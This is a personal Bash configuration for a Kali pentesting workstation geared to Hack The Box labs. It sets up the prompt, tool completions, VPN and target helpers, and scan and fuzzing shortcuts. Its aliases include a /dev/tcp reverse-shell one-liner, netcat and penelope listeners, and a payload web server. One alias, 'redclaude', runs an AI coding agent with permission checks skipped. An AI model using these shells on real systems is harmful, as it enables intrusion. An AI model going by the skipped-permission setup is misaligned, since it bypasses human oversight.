# Flyline is a Bash loadable builtin. Keep its setup isolated so that removing
# this source line restores the stock Kali Bash prompt.
if ! declare -p FLYLINE_LIBRARY >/dev/null 2>&1; then
    FLYLINE_LIBRARY="$HOME/.local/lib/libflyline.so"
fi

if [[ ! -r "$FLYLINE_LIBRARY" ]]; then
    printf 'flyline: library not found: %s\n' "$FLYLINE_LIBRARY" >&2
    return
fi

if [[ $(type -t flyline) != builtin ]]; then
    enable -f "$FLYLINE_LIBRARY" flyline || return
fi

__flyline_theme_color() {
    local colour
    colour=$(omarchy-theme-color "$1" 2>/dev/null) || colour=$2
    [[ $colour =~ ^#[[:xdigit:]]{6}$ ]] || colour=$2
    printf '%s' "$colour"
}

FLYLINE_BACKGROUND=$(__flyline_theme_color background '#1a1b26')
FLYLINE_FOREGROUND=$(__flyline_theme_color foreground '#a9b1d6')
FLYLINE_ACCENT=$(__flyline_theme_color accent '#7aa2f7')
FLYLINE_RED=$(__flyline_theme_color red '#f7768e')
FLYLINE_GREEN=$(__flyline_theme_color green '#9ece6a')
FLYLINE_YELLOW=$(__flyline_theme_color yellow '#e0af68')
FLYLINE_MAGENTA=$(__flyline_theme_color magenta '#ad8ee6')
FLYLINE_CYAN=$(__flyline_theme_color cyan '#449dab')
FLYLINE_MUTED=$(__flyline_theme_color muted '#414868')
FLYLINE_SELECTION=$(__flyline_theme_color selection '#292e42')

__flyline_hex_to_rgb() {
    local hex=${1#\#}
    printf '%d;%d;%d' "0x${hex:0:2}" "0x${hex:2:2}" "0x${hex:4:2}"
}

FLYLINE_ACCENT_RGB=$(__flyline_hex_to_rgb "$FLYLINE_ACCENT")
FLYLINE_CYAN_RGB=$(__flyline_hex_to_rgb "$FLYLINE_CYAN")
FLYLINE_GREEN_RGB=$(__flyline_hex_to_rgb "$FLYLINE_GREEN")
FLYLINE_RED_RGB=$(__flyline_hex_to_rgb "$FLYLINE_RED")
FLYLINE_MAGENTA_RGB=$(__flyline_hex_to_rgb "$FLYLINE_MAGENTA")
FLYLINE_MUTED_RGB=$(__flyline_hex_to_rgb "$FLYLINE_MUTED")
unset -f __flyline_theme_color __flyline_hex_to_rgb

# Preserve the useful history accumulated in Zsh while Bash becomes the
# interactive shell. New Bash commands are appended immediately as well.
if [[ -z "${__FLYLINE_ZSH_HISTORY_LOADED:-}" && -r "$HOME/.zsh_history" ]]; then
    flyline --load-zsh-history "$HOME/.zsh_history"
    __FLYLINE_ZSH_HISTORY_LOADED=1
fi
HISTCONTROL=ignoreboth:erasedups
HISTSIZE=50000
HISTFILESIZE=100000
shopt -s histappend cmdhist
PROMPT_COMMAND='history -a; history -n'

# Pipx installs some executables without registering their native completion
# definitions. Avoid preloading NetExec/nxc argcomplete here: it starts Python
# during completion and makes inline suggestions pause while typing those tools.
complete -r nxc netexec NetExec 2>/dev/null || true
for __flyline_completion in \
    bloodyAD bloodyad certipy certipy-ad \
    zeek pipx htb htbx \
    AD-miner pre2k sccmhunter.py paramspider odoomap krb-handler \
    gMSADumper.py getnthash.py gets4uticket.py gettgtpkinit.py \
    targetedKerberoast.py krbrelayx.py addspn.py dnstool.py printerbug.py \
    checkov netexec NetExec nxc plumhound vol volshell; do
    __flyline_completion_path="$HOME/.local/share/bash-completion/completions/$__flyline_completion"
    [[ -r "$__flyline_completion_path" ]] && . "$__flyline_completion_path"
done
unset __flyline_completion __flyline_completion_path

# Follow the active Omarchy palette when present; the fallbacks apply elsewhere.
flyline --set-frame-rate 20 \
    --show-animations false \
    --send-shell-integration-codes only-prompt-pos
flyline set-style --default-theme dark \
    "normal-text=$FLYLINE_FOREGROUND" \
    "recognised-command=bold $FLYLINE_CYAN" \
    "unrecognised-command=bold $FLYLINE_RED" \
    "bash-reserved=bold $FLYLINE_MAGENTA" \
    "single-quoted-text=$FLYLINE_GREEN" \
    "double-quoted-text=$FLYLINE_YELLOW" \
    "env-var=bold $FLYLINE_ACCENT" \
    "comment=italic $FLYLINE_MUTED" \
    "secondary-text=$FLYLINE_MUTED" \
    "inline-suggestion=italic $FLYLINE_MUTED" \
    "opening-and-closing-pair=bold $FLYLINE_ACCENT" \
    "matching-char=bold $FLYLINE_BACKGROUND on $FLYLINE_YELLOW" \
    "selected-text=bold $FLYLINE_BACKGROUND on $FLYLINE_ACCENT"
if [[ "${TERM,,}:${TERM_PROGRAM,,}" == *kitty* || -n "${TMUX:-}" ]]; then
    # Kitty and tmux need the native cursor for reliable prompt-state detection.
    flyline set-cursor --backend terminal
else
    flyline set-cursor \
        --backend flyline \
        --style "$FLYLINE_ACCENT" \
        --effect fade \
        --effect-easing in-out-sine \
        --interpolate 18 \
        --interpolate-easing out-cubic
fi
# Keep Backspace/Delete to one character; Ctrl+Backspace/Delete handles words.
flyline editor \
    --auto-close-chars false \
    --show-inline-history true \
    --select-with-mouse true
flyline suggestions \
    --auto-suggest true \
    --use-flycomp true \
    --sort-order mtime \
    --num-suggestion-rows 6 \
    --flycomp-blacklist nxc netexec NetExec
flyline suggestions set-fuzzy-mode all
if [[ -n "${TMUX:-}" ]]; then
    # Inside tmux, tmux owns the mouse: wheel scroll, drag-to-copy and clicks
    # must reach tmux copy mode instead of being captured by the prompt.
    flyline mouse --mode disabled --change-shape false
    flyline editor --select-with-mouse false
else
    flyline mouse --mode smart --change-shape true
fi

# Asynchronous Git state and command duration keep the prompt informative
# without making large repositories delay the next command.
if command -v starship >/dev/null 2>&1; then
    flyline create-prompt-widget custom \
        --name FLYLINE_GIT \
        --command 'starship module git_branch' \
        --placeholder prev
else
    flyline create-prompt-widget custom \
        --name FLYLINE_GIT \
        --command /usr/bin/true
fi
flyline create-prompt-widget last-command-duration \
    --name FLYLINE_LAST_COMMAND_DURATION

__flyline_update_prompt() {
    local last_status=$?
    local prompt_mark prompt_colour

    history -a
    history -n

    if (( last_status == 0 )); then
        prompt_mark='$'
        prompt_colour="\\[\\e[1;38;2;${FLYLINE_GREEN_RGB}m\\]"
    else
        prompt_mark="!${last_status} $"
        prompt_colour="\\[\\e[1;38;2;${FLYLINE_RED_RGB}m\\]"
    fi

    PS1="\\[\\e[38;2;${FLYLINE_ACCENT_RGB}m\\]╭─[\\[\\e[1;38;2;${FLYLINE_CYAN_RGB}m\\]\\u@\\h\\[\\e[38;2;${FLYLINE_ACCENT_RGB}m\\]]─[\\[\\e[1;38;2;${FLYLINE_MAGENTA_RGB}m\\]\\w\\[\\e[38;2;${FLYLINE_ACCENT_RGB}m\\]]\\[\\e[0m\\] FLYLINE_GIT\\n\\[\\e[38;2;${FLYLINE_ACCENT_RGB}m\\]╰─${prompt_colour}${prompt_mark}\\[\\e[0m\\] "
}

# Flyline supports a right prompt and transient prompts directly.
RPS1="\\[\\e[38;2;${FLYLINE_MUTED_RGB}m\\]\\D{%H:%M} · FLYLINE_LAST_COMMAND_DURATION\\[\\e[0m\\]\\n"
PS1_FILL="\\[\\e[38;2;${FLYLINE_MUTED_RGB}m\\]─\\[\\e[0m\\]"
PS1_FINAL="\\[\\e[38;2;${FLYLINE_GREEN_RGB}m\\]$\\[\\e[0m\\] "
RPS1_FINAL=''
PS1_FILL_FINAL=''
PROMPT_COMMAND=(__flyline_update_prompt)

# Keep the most-used conveniences from the existing Zsh setup.
__flyline_path_prepend() {
    [[ -d "$1" ]] || return
    PATH=":${PATH}:"
    PATH="${PATH//:$1:/:}"
    PATH="${PATH#:}"
    PATH="${PATH%:}"
    PATH="$1${PATH:+:$PATH}"
}
__flyline_path_prepend "$HOME/.cargo/bin"
__flyline_path_prepend "$HOME/.dotnet/tools"
__flyline_path_prepend "$HOME/go/bin"
__flyline_path_prepend "$HOME/.pdtm/go/bin"
__flyline_path_prepend "$HOME/.npm-global/bin"
__flyline_path_prepend "${KREW_ROOT:-$HOME/.krew}/bin"
__flyline_path_prepend /home/linuxbrew/.linuxbrew/sbin
__flyline_path_prepend /home/linuxbrew/.linuxbrew/bin
__flyline_path_prepend "$HOME/.local/bin"
export PATH
unset -f __flyline_path_prepend

if command -v zoxide >/dev/null 2>&1; then
    eval "$(zoxide init bash)"
fi
if command -v eza >/dev/null 2>&1; then
    alias ls='eza --icons --group-directories-first'
    alias ll='eza -lah --icons --group-directories-first'
fi
if command -v bat >/dev/null 2>&1; then
    alias bat='bat --paging=never'
fi

export NVM_DIR="$HOME/.config/nvm"
__flyline_load_nvm() {
    unset -f node npm npx nvm __flyline_load_nvm
    [[ -s "$NVM_DIR/nvm.sh" ]] && . "$NVM_DIR/nvm.sh"
    [[ -s "$NVM_DIR/bash_completion" ]] && . "$NVM_DIR/bash_completion"
}
if [[ -s "$NVM_DIR/nvm.sh" ]]; then
    nvm() { __flyline_load_nvm; nvm "$@"; }
    node() { __flyline_load_nvm; node "$@"; }
    npm() { __flyline_load_nvm; npm "$@"; }
    npx() { __flyline_load_nvm; npx "$@"; }
fi

alias serve='python3 -m http.server 8000'
alias serveup='python3 -m uploadserver 8000'
if command -v xxd >/dev/null 2>&1; then
    alias hex='xxd'
else
    alias hex='od -Ax -tx1z -v'
fi
alias myip='ip -4 addr show tun0 2>/dev/null | grep inet | awk "{print \$2}" | cut -d/ -f1 || hostname -I | awk "{print \$1}"'
alias listen='nc -lvnp'
alias revshell='echo "bash -i >& /dev/tcp/$(myip)/4444 0>&1 | base64 -w0" '
alias subs='subfinder -all -silent'
if command -v httpx-pd >/dev/null 2>&1; then
    alias httpx='httpx-pd'
    alias probe='httpx-pd -silent -title -tech-detect -status-code'
elif command -v httpx >/dev/null 2>&1; then
    alias probe='httpx -silent -title -tech-detect -status-code'
fi
[[ -d /opt/tools/gtfobins/_gtfobins ]] && alias gtfo='cd /opt/tools/gtfobins/_gtfobins && ls'
[[ -d /opt/tools/lolbas/yml/OSBinaries ]] && alias lolbas='cd /opt/tools/lolbas/yml/OSBinaries && ls'
[[ -d /opt/tools/PayloadsAllTheThings ]] && alias payloads='cd /opt/tools/PayloadsAllTheThings && ls'
# Clear the screen AND the scrollback (tmux history too) so old prompts don't pile up.
__clear_all() { clear; printf '\e[3J'; [[ -n "${TMUX:-}" ]] && tmux clear-history; }
alias cls='__clear_all'
alias c='__clear_all'
alias bashrc='vim ~/.bashrc'
alias zshrc='vim ~/.zshrc'
alias vimrc='vim ~/.vimrc'
alias tmuxrc='vim ~/.tmux.conf'
alias reload='source ~/.bashrc'
alias ..='cd ..'
alias ...='cd ../..'
alias ....='cd ../../..'
alias .....='cd ../../../..'
alias -- -='cd -'
alias rm='rm -i'
alias cp='cp -i'
alias mv='mv -i'
alias h='history'
alias history='builtin history'
alias which-command='type -a'
alias hg='history | grep'
alias psg='ps aux | grep -v grep | grep'
alias ports='ss -tulpn'
alias ip4='ip -4 addr show'
alias ping='ping -c 5'
alias df='df -h'
alias du='du -h'
alias free='free -h'
alias gs='git status'
alias gc='git commit -m'
alias gp='git push'
alias gl='git log --oneline --graph --decorate -20'
alias d='docker'
alias dc='docker compose'
alias dps='docker ps'
alias dpsa='docker ps -a'
alias pkgadd='sudo apt install'
alias sysupdate='sudo apt update && sudo apt full-upgrade'
alias pkgsearch='apt search'
alias http='python3 -m http.server'
alias winr='WINEDEBUG=-all wine'
[[ -d $HOME/payloads ]] && alias servepl='cd ~/payloads && python3 -m http.server 8000'
alias pen='penelope'
alias pen4444='penelope 4444 -i tun0'
alias pen9001='penelope 9001 -i tun0'
alias kymera='fping -a -g'
alias tunip='ip -4 addr show tun0 2>/dev/null | grep inet | awk "{print \$2}" | cut -d/ -f1'
alias vpnstat='ip a show tun0 2>/dev/null && printf "\n" && pgrep -a openvpn'
alias oscan='sudo nmap -sC -sV --min-rate 5000 -p- -vv -oA nmap/fullscan'
[[ -x $HOME/LABS/HTB/Evasion/revgen.py ]] && alias revgen="$HOME/LABS/HTB/Evasion/revgen.py"
alias redclaude='claude --allow-dangerously-skip-permissions'
if command -v nvim >/dev/null 2>&1; then
    alias vim='nvim'
elif command -v vi >/dev/null 2>&1; then
    alias vim='vi'
fi

export DOTNET_CLI_TELEMETRY_OPTOUT=1
export DOTNET_NOLOGO=1
export DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export WINEDEBUG=-all

function ntlmrelayx.py {
    /usr/bin/python3 -c \
        'import os, sys; os.set_blocking(sys.stdin.fileno(), True); os.execv(sys.argv[1], sys.argv[1:])' \
        "$HOME/.local/share/pipx/venvs/impacket/bin/ntlmrelayx.py" "$@"
}

mkcd() {
    [[ $# -eq 1 ]] || {
        printf 'usage: mkcd DIRECTORY\n' >&2
        return 2
    }
    mkdir -p -- "$1" && cd -- "$1"
}

extract() {
    [[ $# -eq 1 ]] || {
        printf 'usage: extract ARCHIVE\n' >&2
        return 2
    }
    [[ -f $1 ]] || {
        printf 'extract: file not found: %s\n' "$1" >&2
        return 1
    }

    case $1 in
        *.tar.bz2|*.tbz2) tar --extract --bzip2 --file="$1" ;;
        *.tar.gz|*.tgz)   tar --extract --gzip --file="$1" ;;
        *.tar.xz)         tar --extract --xz --file="$1" ;;
        *.tar)            tar --extract --file="$1" ;;
        *.bz2)            bunzip2 -- "$1" ;;
        *.rar)            unrar x -- "$1" ;;
        *.gz)             gunzip -- "$1" ;;
        *.zip)            unzip -- "$1" ;;
        *.Z)              uncompress -- "$1" ;;
        *.7z)             7z x -- "$1" ;;
        *)
            printf 'extract: unsupported format: %s\n' "$1" >&2
            return 2
            ;;
    esac
}

_extract_complete() {
    local cur=${COMP_WORDS[COMP_CWORD]}
    COMPREPLY=( $(compgen -f -- "$cur") )
    compopt -o filenames 2>/dev/null || true
}
complete -F _extract_complete extract

vpn() {
    local vpn_dir="$HOME/VPN/HTB"
    local vpn_file= candidate base ip

    if [[ $# -eq 0 ]]; then
        printf 'Available VPN profiles in %s:\n' "$vpn_dir"
        for candidate in "$vpn_dir"/*.ovpn; do
            [[ -e $candidate ]] || continue
            base=${candidate##*/}
            printf '  - %s\n' "${base%.ovpn}"
        done
        printf '\nUsage: vpn PROFILE\n       vpn -k\n'
        return 0
    fi
    [[ $# -eq 1 ]] || {
        printf 'usage: vpn PROFILE|-k|kill\n' >&2
        return 2
    }

    if [[ $1 == -k || $1 == kill ]]; then
        printf '[+] Stopping active OpenVPN processes...\n'
        sudo pkill -INT -x openvpn 2>/dev/null || true
        sleep 1
        if pgrep -x openvpn >/dev/null; then
            sudo pkill -KILL -x openvpn
        fi
        printf '[+] VPN stopped.\n'
        return 0
    fi

    if [[ -f "$vpn_dir/$1.ovpn" ]]; then
        vpn_file="$vpn_dir/$1.ovpn"
    elif [[ -f "$vpn_dir/$1" ]]; then
        vpn_file="$vpn_dir/$1"
    else
        for candidate in "$vpn_dir"/*.ovpn; do
            [[ -e $candidate ]] || continue
            base=${candidate##*/}
            if [[ ${base,,} == *"${1,,}"* ]]; then
                vpn_file=$candidate
                break
            fi
        done
    fi

    if [[ ! -f $vpn_file ]]; then
        printf 'vpn: profile not found: %s\n' "$1" >&2
        return 1
    fi

    if pgrep -x openvpn >/dev/null; then
        printf '[i] Stopping the current VPN first...\n'
        sudo pkill -INT -x openvpn
        sleep 2
    fi

    base=${vpn_file##*/}
    printf '[+] Connecting with %s...\n' "$base"
    sudo openvpn --config "$vpn_file" --daemon \
        --log "/tmp/vpn-${base%.ovpn}.log"

    printf '[.] Waiting for tun0'
    for ((candidate = 0; candidate < 15; candidate++)); do
        if ip -4 addr show tun0 2>/dev/null | grep -q 'inet '; then
            ip=$(ip -4 -o addr show tun0 | awk '$3 == "inet" {sub(/\/.*/, "", $4); print $4; exit}')
            printf '\n[+] Connected. tun0: %s\n' "$ip"
            return 0
        fi
        printf '.'
        sleep 1
    done

    printf '\nvpn: timed out; inspect /tmp/vpn-%s.log\n' "${base%.ovpn}" >&2
    return 1
}

_vpn_complete() {
    local cur=${COMP_WORDS[COMP_CWORD]} candidate base
    local -a candidates=(-k kill)

    for candidate in "$HOME/VPN/HTB"/*.ovpn; do
        [[ -e $candidate ]] || continue
        base=${candidate##*/}
        candidates+=("${base%.ovpn}")
    done
    COMPREPLY=()
    for candidate in "${candidates[@]}"; do
        [[ $candidate == "$cur"* ]] && COMPREPLY+=("$candidate")
    done
}
complete -F _vpn_complete vpn

export HTB_TARGET_FILE="$HOME/.htb_target"
export WL_DNS="/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt"
export WL_DIR="/usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt"

__flyline_valid_ipv4() {
    local address=$1 octet
    local -a octets
    IFS=. read -r -a octets <<< "$address"
    [[ ${#octets[@]} -eq 4 ]] || return 1
    for octet in "${octets[@]}"; do
        [[ $octet =~ ^[0-9]{1,3}$ ]] || return 1
        (( 10#$octet <= 255 )) || return 1
    done
}

__flyline_valid_hostname() {
    [[ $1 =~ ^([A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?\.)*[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?$ ]]
}

__flyline_load_target() {
    [[ -r $HTB_TARGET_FILE ]] || return 0
    local key value
    while IFS='=' read -r key value; do
        key=${key#export }
        value=${value#\"}
        value=${value%\"}
        case $key in
            IP)
                __flyline_valid_ipv4 "$value" && export IP=$value
                ;;
            RHOST)
                __flyline_valid_hostname "$value" && export RHOST=$value
                ;;
        esac
    done < "$HTB_TARGET_FILE"
}
__flyline_load_target

tgt() {
    local target_tmp escaped_host

    if [[ ${1:-} == -c || ${1:-} == clear ]]; then
        unset IP RHOST
        rm -f -- "$HTB_TARGET_FILE"
        printf '[+] Target cleared.\n'
        return 0
    fi
    if [[ $# -eq 0 ]]; then
        if [[ -n ${IP:-} ]]; then
            printf '[i] Target: IP=%s HOST=%s\n' "$IP" "${RHOST:-<none>}"
        else
            printf 'tgt: no target; usage: tgt IP [HOSTNAME]\n' >&2
        fi
        return 0
    fi
    (( $# <= 2 )) || {
        printf 'usage: tgt IP [HOSTNAME]\n' >&2
        return 2
    }
    __flyline_valid_ipv4 "$1" || {
        printf 'tgt: invalid IPv4 address: %s\n' "$1" >&2
        return 2
    }
    if [[ -n ${2:-} ]] && ! __flyline_valid_hostname "$2"; then
        printf 'tgt: invalid hostname: %s\n' "$2" >&2
        return 2
    fi

    export IP=$1
    if [[ -n ${2:-} ]]; then
        export RHOST=$2
        escaped_host=${RHOST//./\\.}
        sudo sed -i "/[[:space:]]${escaped_host}$/d" /etc/hosts
        printf '%s %s\n' "$IP" "$RHOST" | sudo tee -a /etc/hosts >/dev/null
        printf '[+] /etc/hosts: %s %s\n' "$IP" "$RHOST"
    else
        unset RHOST
    fi

    target_tmp=$(mktemp "${HTB_TARGET_FILE}.XXXXXX") || return 1
    chmod 0600 "$target_tmp"
    printf 'IP=%s\n' "$IP" > "$target_tmp"
    [[ -n ${RHOST:-} ]] && printf 'RHOST=%s\n' "$RHOST" >> "$target_tmp"
    mv -f -- "$target_tmp" "$HTB_TARGET_FILE"
    printf '[+] Target: IP=%s HOST=%s\n' "$IP" "${RHOST:-<none>}"
}

_tgt_complete() {
    local cur=${COMP_WORDS[COMP_CWORD]}
    if (( COMP_CWORD == 1 )); then
        COMPREPLY=( $(compgen -W '-c clear' -- "$cur") )
    else
        COMPREPLY=()
    fi
}
complete -F _tgt_complete tgt

vhost() {
    [[ $# -ge 1 && $# -le 2 ]] || {
        printf 'usage: vhost DOMAIN [WORDLIST]\n' >&2
        return 2
    }
    [[ -n ${IP:-} ]] || {
        printf 'vhost: set a target first with: tgt IP [HOSTNAME]\n' >&2
        return 1
    }
    local domain=$1 wordlist=${2:-$WL_DNS}
    [[ -r $wordlist ]] || {
        printf 'vhost: wordlist not readable: %s\n' "$wordlist" >&2
        return 1
    }
    ffuf -w "$wordlist" -H "Host: FUZZ.$domain" -u "http://$IP" -c -ac
}

_vhost_complete() {
    local cur=${COMP_WORDS[COMP_CWORD]}
    if (( COMP_CWORD == 2 )); then
        COMPREPLY=( $(compgen -f -- "$cur") )
        compopt -o filenames 2>/dev/null || true
    else
        COMPREPLY=()
    fi
}
complete -F _vhost_complete vhost

fdir() {
    [[ $# -ge 1 ]] || {
        printf 'usage: fdir URL [WORDLIST] [FFUF_ARGS...]\n' >&2
        return 2
    }
    local url=$1 wordlist=$WL_DIR
    shift
    [[ $url == *FUZZ* ]] || url="${url%/}/FUZZ"
    if [[ -n ${1:-} && -f $1 ]]; then
        wordlist=$1
        shift
    fi
    [[ -r $wordlist ]] || {
        printf 'fdir: wordlist not readable: %s\n' "$wordlist" >&2
        return 1
    }
    ffuf -w "$wordlist" -u "$url" -c "$@"
}

_fdir_complete() {
    local cur=${COMP_WORDS[COMP_CWORD]}
    if (( COMP_CWORD == 2 )); then
        COMPREPLY=( $(compgen -f -- "$cur") )
        compopt -o filenames 2>/dev/null || true
    else
        COMPREPLY=()
    fi
}
complete -F _fdir_complete fdir
